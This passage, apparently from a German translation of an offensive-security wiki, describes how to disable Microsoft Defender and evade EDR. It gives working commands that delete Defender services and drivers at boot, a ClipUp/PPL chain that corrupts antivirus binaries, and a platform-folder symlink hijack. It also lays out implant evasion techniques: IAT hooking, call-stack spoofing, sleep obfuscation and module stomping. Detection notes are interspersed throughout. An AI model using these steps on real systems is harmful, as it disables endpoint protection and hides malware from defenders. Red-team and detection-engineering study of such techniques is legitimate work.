BTR_CLI.exe -chain -item "4|HKLM\SYSTEM\CurrentControlSet\Services\WdFilter" -item "4|HKLM\SYSTEM\CurrentControlSet\Services\WinDefend" -trigger now

# Boot: delete a security driver before its user-mode protection stack starts
BTR_CLI.exe -a 1 -s "C:\Windows\System32\drivers\wd\WdFilter.sys" -trigger boot
```

`Start=0` ist nicht verwendbar, da BTR von `DriverEntry` aus Datei-E/A durchführt, bevor der Speicherstapel und die Verknüpfung `SystemRoot` bereit sind. Mit `Start=1` und der Gruppe mit hoher Priorität `Boot Bus Extender` wird stattdessen Phase 1 ausgeführt: NTFS ist verfügbar, aber viele sicherheitsrelevante Treiber mit Systemstarttyp und EDR-Dienste im Benutzermodus sind noch nicht initialisiert. Boot-Start-Filter wie `WdFilter` sind möglicherweise bereits geladen. BTR kann jedoch ihre Binärdateien oder Dienstkonfiguration vor dem nächsten Start entfernen und Dienstprogramme löschen, bevor der SCM sie startet. ELAM schließt diese Lücke nicht, da BTR nach der Boot-Start-Auswertung ausgeführt wird und eine gültige Microsoft-Signatur trägt.<sup>[[36]](#references)</sup>

Mehrere Aktionen werden in einer Transaktion ausgeführt. Der PoC stellt Aktion 1 für die fest codierte Datei `\SystemRoot\Temp\BootClean.log` voran: BTR erstellt diese Protokolldatei, verarbeitet dann seinen eigenen Löschauftrag und entfernt sie vor dem Entladen. Dadurch werden Spuren reduziert; Feedback unter `<random>.sys:<random>.dat` abzulegen, ermöglicht es, den Treiber und beide Datenströme zusammen zu entfernen.<sup>[[36]](#references)[[37]](#references)</sup>

### <span class="translation-source-anchor" id="high-signal-detection-correlations"></span>Erkennungskorrelationen mit hoher Aussagekraft

Regeln, die nur auf Signaturen basieren, und die Microsoft-Sperrliste für anfällige Treiber verhindern nicht den Missbrauch der vorgesehenen BTR-Funktionalität. Bevorzugen Sie die folgenden Verhaltenskorrelationen und unterscheiden Sie dabei legitime Defender-Abstammung von einem beliebigen Starter.<sup>[[36]](#references)</sup>

- **Sysmon 15:** Das Erstellen von `.sys:changelist` tritt beim Bereitstellen von BTR immer auf. Ein an dieselbe `.sys`-Datei angehängter `.dat`-ADS ist besonders verdächtig, da Defender Feedback normalerweise unter `C:\ProgramData\Microsoft\Windows Defender\Scans\RebootActions\` ablegt.
- **Sysmon 12/13 ohne System 7045:** Korrelieren Sie die direkte Erstellung von `HKLM\SYSTEM\CurrentControlSet\Services\<random>` mit `Args=...:changelist` und `Group=Boot Bus Extender` mit dem Fehlen eines passenden SCM-Installationsereignisses.
- **Sysmon 6 -> 23:** Korrelieren Sie das Laden eines bekannten BTR-Treibers aus einer Nicht-Defender-Abstammung mit einer anschließenden, `System`/PID 4 zugeschriebenen Dateilöschung, insbesondere bei Sicherheitsprogrammen.
- **Sysmon 11 -> 23:** Lösen Sie einen Alarm aus, wenn `\SystemRoot\Temp\BootClean.log` schnell von `System`/PID 4 erstellt und gelöscht wird.
- Beschränken und überprüfen Sie die Zuweisung bzw. Aktivierung von `SeLoadDriverPrivilege`. Eine Microsoft-Signatur allein bietet keine ausreichende Vertrauensgrundlage, wenn ein Treiber eines Sicherheitstools von `cmd.exe`, PowerShell oder einem unbekannten Prozess bereitgestellt wird.

## <span class="translation-source-anchor" id="abusing-protected-process-light-ppl-to-tamper-avedr-with-lolbins"></span>Protected Process Light (PPL) missbrauchen, um AV/EDR mit LOLBINs zu manipulieren

Protected Process Light (PPL) setzt eine Hierarchie aus Signierern und Schutzstufen durch, sodass nur gleich oder höher geschützte Prozesse einander manipulieren können. Aus offensiver Sicht können Sie, wenn Sie eine PPL-fähige Binärdatei rechtmäßig starten und ihre Argumente kontrollieren können, harmlose Funktionen (z. B. Protokollierung) in eine eingeschränkte, durch PPL abgesicherte Schreibfunktion für geschützte Verzeichnisse umwandeln, die von AV/EDR verwendet werden.<sup>[[16]](#references)[[17]](#references)[[18]](#references)[[19]](#references)[[20]](#references)</sup>

Was einen Prozess als PPL ausführt
- Die Ziel-EXE (und alle geladenen DLLs) müssen mit einer PPL-fähigen EKU signiert sein.
- Der Prozess muss mit CreateProcess und den folgenden Flags erstellt werden: `EXTENDED_STARTUPINFO_PRESENT | CREATE_PROTECTED_PROCESS`.
- Es muss eine kompatible Schutzstufe angefordert werden, die dem Signierer der Binärdatei entspricht (z. B. `PROTECTION_LEVEL_ANTIMALWARE_LIGHT` für Anti-Malware-Signierer, `PROTECTION_LEVEL_WINDOWS` für Windows-Signierer). Falsche Stufen führen dazu, dass die Erstellung fehlschlägt.

Eine allgemeinere Einführung in PP/PPL und den LSASS-Schutz finden Sie hier:

{{#ref}}
stealing-credentials/credentials-protections.md
{{#endref}}

Starter-Tools
- Open-Source-Hilfsprogramm: CreateProcessAsPPL (wählt die Schutzstufe aus und leitet Argumente an die Ziel-EXE weiter):
  - [https://github.com/2x7EQ13/CreateProcessAsPPL](https://github.com/2x7EQ13/CreateProcessAsPPL)<sup>[[19]](#references)</sup>
- Verwendungsmuster:

```text
CreateProcessAsPPL.exe <level 0..4> <path-to-ppl-capable-exe> [args...]
# example: spawn a Windows-signed component at PPL level 1 (Windows)
CreateProcessAsPPL.exe 1 C:\Windows\System32\ClipUp.exe <args>
# example: spawn an anti-malware signed component at level 3
CreateProcessAsPPL.exe 3 <anti-malware-signed-exe> <args>
```

LOLBIN-Primitiv: ClipUp.exe
- Die signierte Systembinärdatei `C:\Windows\System32\ClipUp.exe` startet sich selbst erneut und akzeptiert einen Parameter, um eine Protokolldatei in einen vom Aufrufer angegebenen Pfad zu schreiben.
- Wird der Prozess als PPL-Prozess gestartet, erfolgt der Schreibvorgang dateisystemseitig mit PPL-Berechtigungen.
- ClipUp kann Pfade mit Leerzeichen nicht verarbeiten. Verwenden Sie 8.3-Kurznamen, um auf normalerweise geschützte Speicherorte zu verweisen.

Hilfsprogramme für 8.3-Kurznamen
- Kurznamen auflisten: `dir /x` in jedem übergeordneten Verzeichnis.
- Kurzen Pfad in cmd ableiten: `for %A in ("C:\ProgramData\Microsoft\Windows Defender\Platform") do @echo %~sA`

Missbrauchskette (abstrakt)
1) Starten Sie das PPL-fähige LOLBIN (ClipUp) mit `CREATE_PROTECTED_PROCESS` über ein Startprogramm (z. B. CreateProcessAsPPL).
2) Übergeben Sie das ClipUp-Argument für den Protokollpfad, um das Erstellen einer Datei in einem geschützten AV-Verzeichnis zu erzwingen (z. B. Defender Platform). Verwenden Sie bei Bedarf 8.3-Kurznamen.
3) Ist die Zieldatei normalerweise geöffnet oder gesperrt, während das AV ausgeführt wird (z. B. MsMpEng.exe), planen Sie den Schreibvorgang beim Systemstart, bevor das AV gestartet wird, indem Sie einen automatisch startenden Dienst installieren, der zuverlässig früher ausgeführt wird. Überprüfen Sie die Startreihenfolge mit Process Monitor (Startprotokollierung).
4) Beim Neustart erfolgt der durch PPL abgesicherte Schreibvorgang, bevor das AV seine Binärdateien sperrt. Dadurch wird die Zieldatei beschädigt und der Start verhindert.

Beispielaufruf (Pfade aus Sicherheitsgründen gekürzt oder unkenntlich gemacht):

```text
# Run ClipUp as PPL at Windows signer level (1) and point its log to a protected folder using 8.3 names
CreateProcessAsPPL.exe 1 C:\Windows\System32\ClipUp.exe -ppl C:\PROGRA~3\MICROS~1\WINDOW~1\Platform\<ver>\samplew.dll
```

Hinweise und Einschränkungen
- Der Inhalt, den ClipUp schreibt, lässt sich nicht steuern, sondern nur der Speicherort. Dieses Primitiv eignet sich daher eher zur Beschädigung als zum gezielten Einschleusen von Inhalten.
- Zum Installieren und Starten eines Dienstes sowie für den Neustartzeitraum sind lokale Administratorrechte bzw. SYSTEM-Rechte erforderlich.
- Der Zeitpunkt ist entscheidend: Die Zieldatei darf nicht geöffnet sein. Die Ausführung beim Systemstart vermeidet Dateisperren.

Erkennungsmerkmale
- Prozesserstellung von `ClipUp.exe` mit ungewöhnlichen Argumenten, insbesondere bei übergeordneten Prozessen, die ungewöhnliche Startprogramme sind, rund um den Systemstart.
- Neue Dienste, die so konfiguriert sind, dass sie verdächtige Binärdateien automatisch starten und durchgängig vor Defender/AV gestartet werden. Untersuchen Sie die Erstellung oder Änderung von Diensten vor Fehlern beim Start von Defender.
- Überwachung der Dateiintegrität von Defender-Binärdateien und -Platform-Verzeichnissen; achten Sie auf unerwartete Dateiänderungen oder -erstellungen durch Prozesse mit Schutzprozess-Flags.
- ETW-/EDR-Telemetrie: Achten Sie auf Prozesse, die mit `CREATE_PROTECTED_PROCESS` erstellt wurden, sowie auf die anomale Verwendung von PPL-Schutzstufen durch Nicht-AV-Binärdateien.

Schutzmaßnahmen
- WDAC/Codeintegrität: Beschränken Sie, welche signierten Binärdateien als PPL und unter welchen übergeordneten Prozessen ausgeführt werden dürfen; blockieren Sie ClipUp-Aufrufe außerhalb legitimer Kontexte.
- Diensthygiene: Beschränken Sie das Erstellen und Ändern von automatisch gestarteten Diensten und überwachen Sie Manipulationen der Startreihenfolge.
- Stellen Sie sicher, dass der Manipulationsschutz von Defender und die Early-Launch-Schutzmaßnahmen aktiviert sind; untersuchen Sie Startfehler, die auf eine Beschädigung von Binärdateien hindeuten.
- Erwägen Sie, die Generierung von 8.3-Kurznamen auf Volumes mit Sicherheitstools zu deaktivieren, sofern dies mit Ihrer Umgebung kompatibel ist (gründlich testen).

## <span class="translation-source-anchor" id="tampering-microsoft-defender-via-platform-version-folder-symlink-hijack"></span>Manipulation von Microsoft Defender durch einen Symlink-Hijack des Plattformversionsordners

Windows Defender wählt die Plattform, von der es ausgeführt wird, indem es die Unterordner unter folgendem Pfad aufzählt:
- `C:\ProgramData\Microsoft\Windows Defender\Platform\`

Es wählt den Unterordner mit der lexikografisch höchsten Versionszeichenfolge aus (z. B. `4.18.25070.5-0`) und startet anschließend die Defender-Dienstprozesse von dort (wobei Dienst- und Registrierungspfade entsprechend aktualisiert werden). Bei dieser Auswahl werden Verzeichniseinträge einschließlich Verzeichnis-Reparse-Points (Symlinks) als vertrauenswürdig behandelt. Ein Administrator kann dies nutzen, um Defender auf einen für Angreifer beschreibbaren Pfad umzuleiten und DLL-Sideloading oder eine Dienstunterbrechung zu bewirken.<sup>[[21]](#references)[[22]](#references)</sup>

Voraussetzungen
- Lokaler Administrator (erforderlich, um Verzeichnisse/Symlinks im Platform-Ordner zu erstellen)
- Möglichkeit, einen Neustart durchzuführen oder eine erneute Auswahl der Defender-Plattform auszulösen (Dienstneustart beim Systemstart)
- Es werden nur integrierte Tools benötigt (mklink)

Warum es funktioniert
- Defender blockiert Schreibvorgänge in seinen eigenen Ordnern, doch bei der Plattformauswahl werden Verzeichniseinträge als vertrauenswürdig behandelt und es wird die lexikografisch höchste Version gewählt, ohne zu prüfen, ob das Ziel auf einen geschützten bzw. vertrauenswürdigen Pfad verweist.

Schritt für Schritt (Beispiel)
1) Erstellen Sie einen beschreibbaren Klon des aktuellen Plattformordners, z. B. `C:\TMP\AV`:
```cmd
set SRC="C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.25070.5-0"
set DST="C:\TMP\AV"
robocopy %SRC% %DST% /MIR
```
2) Erstellen Sie im Ordner Platform einen Verzeichnissymlink mit einer höheren Versionsnummer, der auf Ihren Ordner verweist:
```cmd
mklink /D "C:\ProgramData\Microsoft\Windows Defender\Platform\5.18.25070.5-0" "C:\TMP\AV"
```
3) Lösen Sie die Auswahl aus (ein Neustart wird empfohlen):
```cmd
shutdown /r /t 0
```
4) Überprüfen Sie, ob MsMpEng.exe (WinDefend) vom umgeleiteten Pfad aus ausgeführt wird:
```powershell
Get-Process MsMpEng | Select-Object Id,Path
# or
wmic process where name='MsMpEng.exe' get ProcessId,ExecutablePath
```
Der neue Prozesspfad sollte unter `C:\TMP\AV\` angezeigt werden; außerdem sollten die Dienstkonfiguration und die Registrierung diesen Speicherort widerspiegeln.

Möglichkeiten nach der Ausnutzung
- DLL-Sideloading/Codeausführung: Legen Sie DLLs, die Defender aus seinem Anwendungsverzeichnis lädt, ab oder ersetzen Sie sie, um Code in den Defender-Prozessen auszuführen. Siehe den obigen Abschnitt: [DLL-Sideloading und Proxying](#dll-sideloading--proxying).
- Dienst-Kill/Denial: Entfernen Sie den Versionssymlink, damit sich der konfigurierte Pfad beim nächsten Start nicht auflösen lässt und Defender nicht startet:
```cmd
rmdir "C:\ProgramData\Microsoft\Windows Defender\Platform\5.18.25070.5-0"
```

> [!TIP]
> Beachten Sie, dass diese Technik allein keine Rechteausweitung ermöglicht; sie erfordert Administratorrechte.

## <span class="translation-source-anchor" id="apiiat-hooking--call-stack-spoofing-with-pic-crystal-kit-style"></span>API-/IAT-Hooking + Call-Stack-Spoofing mit PIC (im Stil von Crystal Kit)

Red Teams können die Laufzeitumgehung aus dem C2-Implantat in das Zielmodul selbst verlagern, indem sie dessen Import Address Table (IAT) hooken und ausgewählte APIs über angreiferkontrollierten, positionsunabhängigen Code (PIC) leiten. Dadurch lässt sich die Umgehung auf mehr als die kleine API-Oberfläche verallgemeinern, die viele Kits bereitstellen (z. B. CreateProcessA), und derselbe Schutz auf BOFs und Post-Exploitation-DLLs ausweiten.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

Grundlegendes Vorgehen
- Stagen Sie einen PIC-Blob mithilfe eines Reflective Loaders (vorangestellt oder als Begleitdatei) zusammen mit dem Zielmodul. Der PIC muss in sich geschlossen und positionsunabhängig sein.
- Während die Host-DLL geladen wird, durchlaufen Sie ihren IMAGE_IMPORT_DESCRIPTOR und ändern die IAT-Einträge der ausgewählten Importe (z. B. CreateProcessA/W, CreateThread, LoadLibraryA/W, VirtualAlloc), sodass sie auf schlanke PIC-Wrapper verweisen.
- Jeder PIC-Wrapper führt vor dem Tail-Call an die echte API Umgehungsmaßnahmen aus. Typische Maßnahmen sind:
  - Speicher vor und nach dem Aufruf maskieren bzw. demaskieren (z. B. Beacon-Bereiche verschlüsseln, RWX→RX, Seitennamen/Berechtigungen ändern) und anschließend wiederherstellen.
  - Call-Stack-Spoofing: Erstellen Sie einen harmlos wirkenden Stack und wechseln Sie zur Ziel-API, sodass die Call-Stack-Analyse die erwarteten Frames auflöst.<sup>[[9]](#references)</sup>
- Exportieren Sie aus Kompatibilitätsgründen eine Schnittstelle, über die ein Aggressor-Skript (oder ein Äquivalent) registrieren kann, welche APIs für Beacon, BOFs und Post-Ex-DLLs gehookt werden sollen.

Warum hier IAT-Hooking?
- Funktioniert mit jedem Code, der den gehookten Import verwendet, ohne den Tool-Code zu ändern oder sich darauf zu verlassen, dass Beacon bestimmte APIs als Proxy bereitstellt.
- Deckt Post-Ex-DLLs ab: Durch das Hooken von LoadLibrary* können Sie das Laden von Modulen abfangen (z. B. System.Management.Automation.dll, clr.dll) und dieselbe Maskierungs-/Stack-Umgehung auf deren API-Aufrufe anwenden.
- Stellt die zuverlässige Verwendung von Post-Ex-Befehlen zum Starten von Prozessen gegen Erkennungsverfahren auf Basis des Call-Stacks wieder her, indem CreateProcessA/W umschlossen wird.

Minimales IAT-Hook-Schema (Pseudocode in x64 C/C++)
```c
// For each IMAGE_IMPORT_DESCRIPTOR
//  For each thunk in the IAT
//    if imported function == "CreateProcessA"
//       WriteProcessMemory(local): IAT[idx] = (ULONG_PTR)Pic_CreateProcessA_Wrapper;
// Wrapper performs: mask(); stack_spoof_call(real_CreateProcessA, args...); unmask();
```
Hinweise
- Wenden Sie den Patch nach den Relokationen/ASLR und vor der ersten Verwendung des Imports an. Reflective Loader wie TitanLdr/AceLdr zeigen das Hooking während DllMain des geladenen Moduls.
- Halten Sie die Wrapper klein und PIC-sicher; ermitteln Sie die echte API über den ursprünglichen IAT-Wert, den Sie vor dem Patchen gespeichert haben, oder über LdrGetProcedureAddress.
- Verwenden Sie für PIC Übergänge von RW → RX und vermeiden Sie dauerhaft beschreibbare und ausführbare Seiten.

Call-Stack-Spoofing-Stub
- PIC-Stubs im Stil von Draugr erstellen eine gefälschte Aufrufkette (Rücksprungadressen in harmlose Module) und wechseln dann zur echten API.
- Damit werden Erkennungsverfahren umgangen, die bei sensiblen APIs kanonische Stacks von Beacon/BOFs erwarten.
- Mit Stack-Cutting-/Stack-Stitching-Techniken kombinieren, damit der Stack vor dem API-Prolog innerhalb der erwarteten Frames liegt.

Operative Integration
- Den reflektiven Loader den post‑Ex-DLLs voranstellen, damit PIC und Hooks beim Laden der DLL automatisch initialisiert werden.
- Ein Aggressor-Skript verwenden, um Ziel-APIs zu registrieren, sodass Beacon und BOFs transparent denselben Umgehungspfad ohne Codeänderungen nutzen.

Überlegungen zu Erkennung und DFIR
- IAT-Integrität: Einträge, die zu Nicht-Image-Adressen (Heap/anonym) aufgelöst werden; regelmäßige Überprüfung der Importzeiger.
- Stack-Anomalien: Rücksprungadressen, die zu keinem geladenen Image gehören; abrupte Übergänge zu Nicht-Image-PIC; inkonsistente RtlUserThreadStart-Abstammung.
- Loader-Telemetrie: Schreibvorgänge im Prozess auf die IAT, frühe DllMain-Aktivität, die Import-Thunks verändert, unerwartete RX-Bereiche, die beim Laden erstellt werden.
- Umgehung der Image-Ladeüberwachung: Bei Hooking von LoadLibrary* verdächtige Ladevorgänge von Automatisierungs-/CLR-Assemblys überwachen, die mit Ereignissen zur Speicherverschleierung korrelieren.

Verwandte Bausteine und Beispiele
- Reflektive Loader, die während des Ladens IAT-Patching durchführen (z. B. TitanLdr, AceLdr)
- Hooks zur Speicherverschleierung (z. B. simplehook) und Stack-Cutting-PIC (stackcutting)
- PIC-Stubcode zum Spoofing des Aufrufstacks (z. B. Draugr)


## <span class="translation-source-anchor" id="import-time-iat-hooking--sleep-obfuscation-crystal-palacepico"></span>IAT-Hooking zum Importzeitpunkt + Sleep-Verschleierung (Crystal Palace/PICO)

### <span class="translation-source-anchor" id="import-time-iat-hooks-via-a-resident-pico"></span>IAT-Hooks zum Importzeitpunkt über ein residenten PICO

Wenn Sie einen reflektiven Loader kontrollieren, können Sie Importe **während** `ProcessImports()` hooken, indem Sie den `GetProcAddress`-Zeiger des Loaders durch einen benutzerdefinierten Resolver ersetzen, der zuerst Hooks prüft:<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

- Ein **residenten PICO** (persistentes PIC-Objekt) erstellen, das bestehen bleibt, nachdem sich der temporäre Loader-PIC selbst freigegeben hat.
- Eine Funktion `setup_hooks()` exportieren, die den Import-Resolver des Loaders überschreibt (z. B. `funcs.GetProcAddress = _GetProcAddress`).
- In `_GetProcAddress` Importe nach Ordinal überspringen und eine hashbasierte Hook-Suche wie `__resolve_hook(ror13hash(name))` verwenden. Falls ein Hook vorhanden ist, diesen zurückgeben; andernfalls an das echte `GetProcAddress` delegieren.
- Hook-Ziele zur Link-Zeit mit Crystal-Palace-Einträgen der Form `addhook "MODULE$Func" "hook"` registrieren. Der Hook bleibt gültig, weil er sich im residenten PICO befindet.

Dies ermöglicht eine **IAT-Umleitung zum Importzeitpunkt** , ohne den Codeabschnitt der geladenen DLL nach dem Laden zu patchen.

### <span class="translation-source-anchor" id="forcing-hookable-imports-when-the-target-uses-peb-walking"></span>Hookbare Importe erzwingen, wenn das Ziel PEB-Walking verwendet

Hooks zum Importzeitpunkt werden nur ausgelöst, wenn sich die Funktion tatsächlich in der IAT des Ziels befindet. Wenn ein Modul APIs über PEB-Walking plus Hash auflöst (ohne Importeintrag), erzwingen Sie einen echten Import, damit der Loader-Pfad `ProcessImports()` ihn erfasst:

- Die Auflösung gehashter Exporte (z. B. `GetSymbolAddress(..., HASH_FUNC_WAIT_FOR_SINGLE_OBJECT)`) durch eine direkte Referenz wie `&WaitForSingleObject` ersetzen.
- Der Compiler gibt einen IAT-Eintrag aus, der das Abfangen ermöglicht, wenn der reflektive Loader Importe auflöst.

### <span class="translation-source-anchor" id="ekko-style-sleepidle-obfuscation-without-patching-sleep"></span>Ekko-artige Verschleierung im Schlaf-/Leerlaufmodus ohne Patchen von `Sleep()`

Anstatt `Sleep` zu patchen, hooken Sie die **tatsächlich verwendeten Warte-/IPC-Primitiven** des Implantats (`WaitForSingleObject(Ex)`, `WaitForMultipleObjects`, `ConnectNamedPipe`). Bei langen Wartezeiten wird der Aufruf in eine Ekko-artige Verschleierungskette eingebettet, die das Abbild im Speicher während des Leerlaufs verschlüsselt:<sup>[[31]](#references)[[27]](#references)</sup>

- Verwenden Sie `CreateTimerQueueTimer`, um eine Folge von Callbacks zu planen, die `NtContinue` mit präparierten `CONTEXT`-Frames aufrufen.
- Typische Kette (x64): Abbild auf `PAGE_READWRITE` setzen → mit RC4 über `advapi32!SystemFunction032` das gesamte zugeordnete Abbild verschlüsseln → blockierenden Wartevorgang ausführen → mit RC4 entschlüsseln → **abschnittsweise Berechtigungen wiederherstellen** , indem die PE-Abschnitte durchlaufen werden → Abschluss signalisieren.
- `RtlCaptureContext` liefert eine Vorlage für `CONTEXT`; klonen Sie diese in mehrere Frames und setzen Sie die Register (`Rip/Rcx/Rdx/R8/R9`), um jeden Schritt aufzurufen.

Betriebsdetail: Bei langen Wartezeiten „Erfolg“ zurückgeben (z. B. `WAIT_OBJECT_0`), damit der Aufrufer fortfährt, während das Abbild maskiert ist. Dieses Muster verbirgt das Modul während Leerlaufphasen vor Scannern und vermeidet die klassische Signatur „gepatchtes `Sleep()`“.

Erkennungsideen (telemetriebasiert)
- Bursts von `CreateTimerQueueTimer`-Callbacks, die auf `NtContinue` verweisen.
- `advapi32!SystemFunction032` wird auf großen, zusammenhängenden Puffern in Abbildgröße verwendet.
- `VirtualProtect` für einen großen Bereich, gefolgt von einer benutzerdefinierten Wiederherstellung der Berechtigungen für die einzelnen Abschnitte.

### <span class="translation-source-anchor" id="runtime-cfg-registration-for-sleep-obfuscation-gadgets"></span>Laufzeitregistrierung von CFG-Zielen für Schlafverschleierungs-Gadgets

Bei CFG-aktivierten Zielen führt der erste indirekte Sprung zu einem Gadget in der Mitte einer Funktion, etwa `jmp [rbx]` oder `jmp rdi`, normalerweise zum Absturz des Prozesses mit `STATUS_STACK_BUFFER_OVERRUN`, weil das Gadget nicht in den CFG-Metadaten des Moduls enthalten ist. Damit Ekko-/Kraken-artige Ketten in gehärteten Prozessen funktionieren:<sup>[[30]](#references)</sup>

- Registrieren Sie jedes von der Kette verwendete indirekte Ziel mit `NtSetInformationVirtualMemory(..., VmCfgCallTargetInformation, ...)` und `CFG_CALL_TARGET_VALID`-Einträgen.
- Bei Adressen innerhalb geladener Abbilder (`ntdll`, `kernel32`, `advapi32`) muss `MEMORY_RANGE_ENTRY` an der **Abbildbasis** beginnen und die **gesamte Abbildgröße** umfassen.
- Bei manuell zugeordneten/PIC-/gestompten Bereichen sind stattdessen die **Allokationsbasis** und die Allokationsgröße zu verwenden.
- Markieren Sie nicht nur das Dispatch-Gadget, sondern auch indirekt erreichte Exporte (`NtContinue`, `SystemFunction032`, `VirtualProtect`, `GetThreadContext`, `SetThreadContext`, Warte-/Ereignis-Systemaufrufe) sowie alle ausführbaren, vom Angreifer kontrollierten Abschnitte, die zu indirekten Zielen werden.

Dadurch werden schlafende ROP-/JOP-Ketten von „funktioniert nur in Prozessen ohne CFG“ zu einem wiederverwendbaren Primitiv für `explorer.exe`, Browser, `svchost.exe` und andere mit `/guard:cf` kompilierte Endpunkte.

### <span class="translation-source-anchor" id="cet-safe-stack-spoofing-for-sleeping-threads"></span>CET-sicheres Stack-Spoofing für schlafende Threads

Ein vollständiger Austausch von `CONTEXT` ist auffällig und kann auf Systemen mit CET Shadow Stack Probleme verursachen, weil ein gefälschtes `Rip` weiterhin mit dem Hardware-Shadow-Stack übereinstimmen muss. Ein sichereres Muster zur Verschleierung im Schlafzustand ist:<sup>[[30]](#references)</sup>

- Wählen Sie einen anderen Thread im selben Prozess aus und lesen Sie über `NtQueryInformationThread` dessen Stack-Grenzen aus `NT_TIB` / TEB aus (`StackBase`, `StackLimit`).
- Sichern Sie den echten TEB/TIB des aktuellen Threads.
- Den tatsächlichen Schlafkontext mit `GetThreadContext` erfassen.
- Kopieren Sie **nur** den tatsächlichen `Rip` in den Spoof-Kontext und lassen Sie den gefälschten `Rsp`/Stack-Zustand unverändert.
- Während des Schlafintervalls das `NT_TIB` des gefälschten Threads in das aktuelle TEB kopieren, damit Stack-Walker innerhalb eines legitimen Stack-Bereichs auflösen.
- Nach Ende des Wartens das ursprüngliche TIB und den ursprünglichen Threadkontext wiederherstellen.

So bleibt ein mit CET konsistenter Instruktionszeiger erhalten, während EDR-Stack-Walker getäuscht werden, die den Stack-Metadaten des TEB vertrauen, um das Auflösen von Stackframes zu validieren.

### <span class="translation-source-anchor" id="apc-based-alternative-kraken-mask"></span>APC-basierte Alternative: Kraken Mask

Wenn der Timer-Queue-Dispatch zu viele erkennbare Signaturen aufweist, lässt sich dieselbe Abfolge aus Schlafen, Verschlüsseln, Spoofen und Wiederherstellen mithilfe eingereihter APCs aus einem angehaltenen Hilfsthread ausführen:<sup>[[27]](#references)</sup>

- Einen Hilfsthread mit `NtTestAlert` als Einstiegspunkt erstellen.
- Vorbereitete `CONTEXT`-Frames/APCs mit `NtQueueApcThread` in die Warteschlange stellen und mit `NtAlertResumeThread` abarbeiten.
- Den Zustand der Aufrufkette auf dem Heap statt auf dem Stack des Hilfsthreads speichern, um ein Erschöpfen des standardmäßigen 64-KB-Thread-Stacks zu vermeiden.
- `NtSignalAndWaitForSingleObject` verwenden, um das Start-Ereignis atomar zu signalisieren und zu blockieren.
- Den Hauptthread anhalten, bevor TIB/Kontext wiederhergestellt werden (`NtSuspendThread` → Wiederherstellen → `NtResumeThread`), um das Zeitfenster zu verkleinern, in dem ein Scanner einen teilweise wiederhergestellten Stack erfassen könnte.

Damit wird die Signatur `CreateTimerQueueTimer` + `NtContinue` durch eine Hilfsthread-/APC-Signatur ersetzt, während dieselben Ziele für RC4-Maskierung und Stack-Spoofing beibehalten werden.

Zusätzliche Erkennungsideen
- `NtSetInformationVirtualMemory` mit `VmCfgCallTargetInformation` kurz vor Schlafphasen, Wartevorgängen oder APC-Dispatch.
- `GetThreadContext`/`SetThreadContext` in Verbindung mit `WaitForSingleObject(Ex)`, `NtWaitForSingleObject`, `NtSignalAndWaitForSingleObject` oder `ConnectNamedPipe`.
- `NtQueryInformationThread`, gefolgt von direkten Schreibzugriffen auf die Stack-Grenzen im TEB/TIB des aktuellen Threads.
- `NtQueueApcThread`/`NtAlertResumeThread`-Aufrufketten, die indirekt zu `SystemFunction032`, `VirtualProtect` oder Hilfsfunktionen zur Wiederherstellung von Abschnittsberechtigungen führen.
- Die wiederholte Verwendung kurzer Gadget-Signaturen wie `FF 23` (`jmp [rbx]`) oder `FF E7` (`jmp rdi`) als Dispatch-Sprungpunkte innerhalb signierter Module.


## <span class="translation-source-anchor" id="precision-module-stomping"></span>Präzises Module Stomping

Beim Module Stomping werden Payloads aus dem **`.text`-Abschnitt einer DLL ausgeführt, die bereits im Zielprozess abgebildet ist** , statt auffälligen privaten ausführbaren Speicher zuzuweisen oder eine neue Wegwerf-DLL zu laden. Das Überschreibziel sollte ein **geladenes, dateigestütztes Abbild** sein, dessen Codebereich die Payload aufnehmen kann, ohne Codepfade zu beschädigen, die der Prozess noch benötigt.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="reliable-target-selection"></span>Zuverlässige Zielauswahl

Naives Stomping in gängigen Modulen wie `uxtheme.dll` oder `comctl32.dll` ist anfällig: Die DLL ist möglicherweise nicht im Remote-Prozess geladen, und ein zu kleiner Codebereich lässt den Prozess abstürzen. Ein zuverlässigerer Ablauf ist:

1. Enumerieren Sie die Module des Zielprozesses und führen Sie eine **reine Namensliste** der bereits geladenen DLLs.
2. Erstellen Sie zuerst die Payload und notieren Sie ihre **exakte Bytegröße**.
3. Durchsuchen Sie DLL-Kandidaten auf dem Datenträger und vergleichen Sie **`.text` `Misc_VirtualSize`** des PE-Abschnitts mit der Payload-Größe. Das ist aussagekräftiger als die Dateigröße, da es die Größe des ausführbaren Abschnitts **im Speicherabbild** wiedergibt.
4. Analysieren Sie die **Export Address Table (EAT)** und wählen Sie die RVA einer exportierten Funktion als Startoffset für das Überschreiben.
5. Berechnen Sie den **Schadensradius**: Überschreitet die Payload die Grenze der ausgewählten Funktion, überschreibt sie benachbarte Exporte, die im Speicher dahinter liegen.

Typische Hilfsprogramme für Aufklärung und Auswahl aus der Praxis:

```cmd
list-process-dlls.exe -p <PID> -n -o c:\payloads\modules.txt
python find-stompable-dlls.py -d c:\Windows\System32 -i c:\payloads\modules.txt <payload_size>
python dump-exports.py -f <dll_path>
python blast-radius.py -f <dll_path> -fnc <export_name> -s <payload_size>
```

Hinweise zum Betrieb
- Bevorzugen Sie DLLs, die im Remote-Prozess **bereits geladen** sind, um die Telemetrie von `LoadLibrary` und unerwarteten Image-Ladevorgängen zu vermeiden.
- Bevorzugen Sie Exporte, die von der Zielanwendung nur selten ausgeführt werden. Andernfalls können normale Codepfade die überschriebenen Bytes vor oder nach der Thread-Erstellung erreichen.
- Bei großen Implantaten muss die Einbettung des Shellcodes häufig von einem Zeichenfolgenliteral auf einen **Byte-Array-/geschweiften Initialisierer** umgestellt werden, damit der vollständige Puffer im Quellcode des Injectors korrekt dargestellt wird.

Erkennungsmöglichkeiten
- Remote-Schreibvorgänge in **ausführbare, imagegestützte Speicherseiten** (`MEM_IMAGE`, `PAGE_EXECUTE*`) statt in die häufiger verwendeten privaten RWX-/RX-Speicherbereiche.
- Export-Einstiegspunkte, deren Bytes im Speicher nicht mehr mit der zugrunde liegenden Datei auf dem Datenträger übereinstimmen.
- Remote-Threads oder Kontextwechsel, die ihre Ausführung innerhalb eines legitimen DLL-Exports beginnen, dessen erste Bytes kürzlich verändert wurden.
- Verdächtige Folgen von `VirtualProtect(Ex)` / `WriteProcessMemory` auf DLL-`.text`-Seiten, auf die eine Thread-Erstellung folgt.

